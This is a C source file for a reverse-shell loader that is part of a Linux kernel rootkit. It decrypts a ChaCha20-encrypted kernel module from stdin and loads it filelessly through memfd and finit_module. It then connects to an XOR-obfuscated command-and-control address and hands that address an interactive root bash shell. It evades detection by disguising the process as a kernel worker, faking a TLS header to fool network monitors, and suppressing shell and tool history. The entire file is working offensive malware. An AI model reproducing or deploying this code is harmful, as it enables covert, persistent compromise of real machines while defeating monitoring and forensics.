/* loader.c — single-purpose revshell loader (revshell-only design).
 *
 * Flow (linear, no modes):
 *   1. read blob from stdin: [32B key][12B nonce][chacha20 .ko]
 *   2. decrypt → memfd → finit_module (module self-hides on init)
 *   3. connect C2 (raw socket, port 443 — R3; audit-suppressed via
 *      hidden lineage once the module is live)
 *   4. openpty() (R1: TIOCGPTPEER — no /dev/pts path in trace)
 *   5. fork → child: setsid + TIOCSCTTY + dup2 →
 *      execve("/bin/bash", {"bash","--noprofile","--norc"},
 *             env with HISTFILE=/dev/null HISTSIZE=0 TERM=xterm)
 *   6. parent: poll() relay socket ↔ pty master both ways
 *   7. shell exit → clean shutdown (waitpid, close all fds) — the
 *      next ICMP magic packet re-triggers a fresh loader (3.2)
 *
 * Build: gcc -Os -o loader loader.c chacha20.c -lutil && strip loader
 *        (strip; must stay under the 20KB keyring quota — R6)
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stddef.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <poll.h>
#include <termios.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <sys/syscall.h>
#include <arpa/inet.h>
#include <netinet/in.h>
#include <pty.h>
#include <sys/prctl.h>

#ifndef __NR_finit_module
#define __NR_finit_module 313
#endif
#ifndef __NR_memfd_create
#define __NR_memfd_create 319
#endif
/* notrace: prevent function-call instrumentation (perf/ftrace) from
 * creating a cross-reference that exposes the decoded IP string. */
#ifndef notrace
# define notrace __attribute__((noinline))
#endif

/* F5: C2 IP is XOR-encoded by the Makefile; decoded at runtime only.
 * Falls back to "127.0.0.1" XOR 42 when built outside the main Makefile. */
#ifndef NCH_C2_XOR
# define NCH_C2_XOR 42
#endif
#ifndef NCH_C2_IP_ENC
# define NCH_C2_IP_ENC {27,24,29,4,26,4,26,4,27,0}  /* "127.0.0.1" ^ 42 */
#endif
#ifndef C2_PORT
# define C2_PORT 443
#endif

void chacha20_xor(uint8_t *buf, size_t len,
                  const uint8_t key[32], const uint8_t nonce[12],
                  uint32_t counter);

static ssize_t read_all_fd(int fd, uint8_t *buf, size_t len)
{
    size_t off = 0;
    while (off < len) {
        ssize_t r = read(fd, buf + off, len - off);
        if (r <= 0) return -1;
        off += (size_t)r;
    }
    return (ssize_t)off;
}

static uint8_t *read_stdin_all(size_t *n)
{
    size_t cap = 1 << 20, len = 0;
    uint8_t *buf = malloc(cap);
    ssize_t r;
    if (!buf) return NULL;
    while ((r = read(0, buf + len, cap - len)) > 0) {
        len += (size_t)r;
        if (len == cap) {
            cap *= 2;
            uint8_t *nb = realloc(buf, cap);
            if (!nb) { free(buf); return NULL; }
            buf = nb;
        }
    }
    *n = len;
    return buf;
}

/* c2_host_buf: IP decoded at runtime — not a string in the binary */
static char c2_host_buf[64];
static notrace void decode_c2_ip(void) {
    static const unsigned char enc[] = NCH_C2_IP_ENC;
    int i;
    for (i = 0; enc[i]; i++)
        c2_host_buf[i] = (char)(enc[i] ^ NCH_C2_XOR);
    c2_host_buf[i] = '\0';
}

int main(void)
{
    prctl(PR_SET_NAME, "[kworker/0:1]", 0, 0, 0);
    /* ---- 1. blob from stdin (optional) ----
     * When invoked by the ICMP trigger (module already armed), stdin is
     * empty — skip the module load and go straight to C2 + PTY.
     * When invoked by the dropper, stdin has the chacha blob. */
    size_t blob_len = 0;
    uint8_t *blob = read_stdin_all(&blob_len);

    if (blob && blob_len >= 44) {
        uint8_t *key = blob, *nonce = blob + 32, *ct = blob + 44;
        size_t ko_len = blob_len - 44;

        /* ---- 2. decrypt → memfd → finit_module ---- */
        chacha20_xor(ct, ko_len, key, nonce, 1);

        int mfd = (int)syscall(__NR_memfd_create, "kd", 0);
        if (mfd < 0) { perror("memfd"); return 1; }
        size_t off = 0;
        while (off < ko_len) {
            ssize_t w = write(mfd, ct + off, ko_len - off);
            if (w <= 0) { perror("write memfd"); return 1; }
            off += (size_t)w;
        }
        lseek(mfd, 0, SEEK_SET);
        free(blob);

        long rc = syscall(__NR_finit_module, mfd, "", 0);
        close(mfd);
        if (rc < 0 && errno != EEXIST) {
            /* EEXIST = already armed (re-trigger) — success for us */
            fprintf(stderr, "[!] finit_module: %s\n", strerror(errno));
            return 1;
        }
    } else {
        /* no blob on stdin → module already armed (ICMP trigger path) */
        free(blob);
    }


    /* ---- 3. connect C2 (raw socket, no /dev/tcp anywhere) ---- */
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) { perror("socket"); return 1; }
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    /* Port env var name decoded at runtime — not a string literal in binary. */
    {
        static const unsigned char _penv_enc[] = {
            0x14,0x19,0x32,0x05,0x19,0x68,0x05,0x0a,0x35,0x28,0x2e,0x00
        };
        char penv_name[16] = {0};
        int _pi;
        for (_pi = 0; _penv_enc[_pi]; _pi++)
            penv_name[_pi] = (char)(_penv_enc[_pi] ^ 0x5A);
        const char *port_env = getenv(penv_name);
        int runtime_port = (port_env && *port_env) ? atoi(port_env) : 0;
        sa.sin_port = htons((runtime_port > 0 && runtime_port < 65536)
                            ? (unsigned short)runtime_port
                            : C2_PORT);
    }
    decode_c2_ip();
    if (inet_pton(AF_INET, c2_host_buf, &sa.sin_addr) != 1) {
        fprintf(stderr, "[!] bad C2 ip\n"); return 1;
    }
    if (connect(sock, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        perror("connect");
        close(sock);
        return 1;   /* module stays armed; next ICMP re-triggers us */
    }

    /* ---- 3b. traffic blending: first bytes look like a TLS record.
     * A TLS 1.2 ClientHello starts 16 03 01 <len:2>; we send a
     * record-shaped header followed by high-entropy "handshake" bytes
     * so a passive NIDS classifies the flow as TLS on port 443.
     * The C2 skips this prefix before switching to raw PTY. */
    {
        uint8_t hello[5 + 24];
        hello[0] = 0x16;            /* handshake */
        hello[1] = 0x03; hello[2] = 0x01;   /* TLS 1.0 record layer */
        hello[3] = 0x00; hello[4] = 24;      /* length 24 */
        int f = open("/dev/urandom", O_RDONLY);
        if (f >= 0) {
            if (read_all_fd(f, hello + 5, 24) != 24) { /* fallback zeros */ }
            close(f);
        }
        if (write(sock, hello, sizeof(hello)) < 0) { /* best-effort */ }
    }
    /* ---- 4. PTY via openpty (R1: TIOCGPTPEER, no /dev/pts path) ---- */
    int master, slave;
    if (openpty(&master, &slave, NULL, NULL, NULL) < 0) {
        perror("openpty");
        close(sock);
        return 1;
    }

    /* ---- 5. fork → bash on the pty ---- */
    pid_t pid = fork();
    if (pid < 0) {
        perror("fork");
        close(sock); close(master); close(slave);
        return 1;
    }
    if (pid == 0) {
        close(master);
        close(sock);
        setsid();
        ioctl(slave, TIOCSCTTY, 0);
        dup2(slave, 0); dup2(slave, 1); dup2(slave, 2);
        if (slave > 2) close(slave);

        /* Anti-forensics environment (ref: thc-tips-tricks-hacks-cheat-sheet)
         * Prevents shell history, disables readline logging, neutralizes
         * various shell audit mechanisms. */
        char *env[] = {
            /* History suppression — multiple shells + readline */
            "HISTFILE=/dev/null",
            "HISTSIZE=0",
            "HISTFILESIZE=0",
            "HISTCONTROL=ignoreboth:erasedups",
            "HISTIGNORE=*",
            /* Unset history vars for other shells (zsh/fish/etc don't use HIST*) */
            "SAVEHIST=0",           /* zsh */
            "HISTLOG=",             /* older bash variants */
            "HISTORY=",             /* csh/tcsh */
            /* Disable bash PROMPT_COMMAND (can run arbitrary cmds incl. logging) */
            "PROMPT_COMMAND=",
            /* Disable readline history file */
            "INPUTRC=/dev/null",
            /* Suppress Python history (operator may run python) */
            "PYTHONSTARTUP=/dev/null",
            "PYTHON_HISTORY=/dev/null",
            /* Suppress GDB history */
            "GDBHISTFILE=/dev/null",
            /* Suppress less/pager history */
            "LESSHISTFILE=/dev/null",
            /* Standard shell env */
            "TERM=xterm-256color",
            "HOME=/root",
            "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
            "PS1=\\w \\$ ",
            /* Disable core dumps (no crash artifacts) */
            "BASH_ENV=/dev/null",
            NULL
        };
        /* --noprofile: skip /etc/profile (may log) 
         * --norc: skip ~/.bashrc (may log, set PROMPT_COMMAND)
         * -i: interactive (PTY) */
        char *av[] = {"bash", "--noprofile", "--norc", "-i", NULL};
        execve("/bin/bash", av, env);
        /* Fallback: try sh if bash unavailable */
        char *av_sh[] = {"sh", "-i", NULL};
        char *env_sh[] = {
            "HISTFILE=/dev/null", "HISTSIZE=0", "TERM=xterm-256color",
            "HOME=/root", "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
            NULL
        };
        execve("/bin/sh", av_sh, env_sh);
        _exit(127);
    }
    close(slave);

    /* ---- 6. relay socket ↔ pty master ---- */
    struct pollfd pf[2];
    pf[0].fd = sock;    pf[0].events = POLLIN;
    pf[1].fd = master;  pf[1].events = POLLIN;
    uint8_t iobuf[4096];
    int running = 1;

    while (running) {
        pf[0].revents = pf[1].revents = 0;
        if (poll(pf, 2, -1) < 0) {
            if (errno == EINTR) continue;
            break;
        }
        if (pf[0].revents & (POLLIN | POLLHUP)) {
            ssize_t r = read(sock, iobuf, sizeof(iobuf));
            if (r <= 0) break;                       /* C2 closed */
            ssize_t w = write(master, iobuf, (size_t)r);
            (void)w;
        }
        if (pf[1].revents & (POLLIN | POLLHUP)) {
            ssize_t r = read(master, iobuf, sizeof(iobuf));
            if (r <= 0) break;                       /* shell died */
            ssize_t w = write(sock, iobuf, (size_t)r);
            (void)w;
        }
        if (pf[0].revents & POLLERR) break;
        if (pf[1].revents & POLLERR) break;
    }

    /* ---- 7. clean shutdown: no zombie, no fd leak ---- */
    close(master);
    close(sock);
    kill(pid, SIGKILL);   /* belt and braces if still alive */
    int status;
    waitpid(pid, &status, 0);
    return 0;
}
